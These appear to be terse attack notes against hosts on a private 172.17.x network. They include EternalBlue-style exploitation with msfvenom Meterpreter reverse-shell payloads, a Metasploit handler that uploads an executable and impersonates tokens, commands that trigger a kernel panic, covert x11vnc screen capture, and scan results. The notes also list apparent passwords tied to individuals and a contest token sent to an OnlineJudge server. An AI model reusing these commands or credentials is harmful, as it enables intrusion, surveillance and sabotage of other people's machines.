```bash
nmap -n -p 445 --script=vuln 172.17.227.65-200
nmblookup -A <ip>
msfvenom --payload windows/meterpreter/reverse_tcp LPORT=172.17.227.104 LPORT=4444 -o shellcode.bin
cat sc_x86_kernel.bin shellcode.bin > sc_x86.bin
./Win7Blue
nmap 172.17.226.0/24 -p 4444
nmap -sn 172.17.226.0/24
```

```msfg
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set rhost 172.17.227.65-220
set lhost 172.17.227.104
run
upload lemonlime.exe
use incognito
list_tokens -u
impersonate_token <token>
shell
```

```sh
# 确认 sysrq 已启用
echo 1 > /proc/sys/kernel/sysrq

# 触发 panic
echo c > /proc/sysrq-trigger
```

CQ: `cQ569535536`
FZ: `Asdfz_241001` `FZ_241001` `admin1234`

Capture 
```sh
llks -s -m /usr/local/bin/llkk.cnf -o /tmp/xxxxxxxx
su noi -s /bin/sh
x11vnc -storepasswd
openssl rand -base64 20 | cut -c1-20
su noi -s /bin/sh
x11vnc -viewonly -display :0 -rfbauth ~/.vnc/passwd &
```

`Ew2IEOEcEkTD4aBYwukD` (227)
`1b2uns3wOz0OxNS2mODb` (226 PXB)
`KZb3MSs0tHcWnCIb12XZ` (226 WSY)
`DH6gxMPAvBq7BllvoyBY` (226)
`JPtJjLGMXlt3GJ0QVETS` (226 SZS)
`be1HH4Vod8DTEkWGvyZj` (226 CZ)
`od/ooUroBxjycWjlhw7u` (226 ZZY)

|IP|Port|
|:-:|:-:|
172.17.227.69|TEC1
172.17.227.70|A01
172.17.227.80|B02
172.17.227.83|B05
172.17.227.87|C01
172.17.227.88|C02
172.17.227.92|C06
172.17.227.95|D01
172.17.227.120|D02

```nmap
Nmap scan report for 172.17.226.200
Host is up (0.0011s latency).
Not shown: 65522 filtered tcp ports (no-response)
PORT      STATE SERVICE
21/tcp    open  ftp
22/tcp    open  ssh
80/tcp    open  http
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
443/tcp   open  https
445/tcp   open  microsoft-ds
990/tcp   open  ftps
3389/tcp  open  ms-wbt-server
5040/tcp  open  unknown
5357/tcp  open  wsdapi
7680/tcp  open  pando-pub
8080/tcp  open  http-proxy
49669/tcp open  unknown
```

172.17.226.220 PXB
172.17.226.203 WSY
172.17.226.213 WTZ
172.17.226.209 SZS
172.17.226.208 CZ
172.17.226.210 ZZY

```js
const response = await fetch(
    'http://172.17.226.198/OnlineJudge/virtual_start.php',
    {
        method: 'POST',
        headers: {'Content-Type': 'application/x-www-form-urlencoded'},
        credentials: 'same-origin',
        body: new URLSearchParams({
            contest_id: '1628',
            token: '90bf1e516144bfc28c1df7f6a220559d'
        })
    }
);
console.log('Status:', response.status);            // 查看 HTTP 状态
console.log('Redirected:', response.redirected);    // 查看是否发生跳转
console.log('URL:', response.url);                  // 查看最终 URL
const html = await response.text();                 // 获取服务器返回的 HTML
console.log(html);
```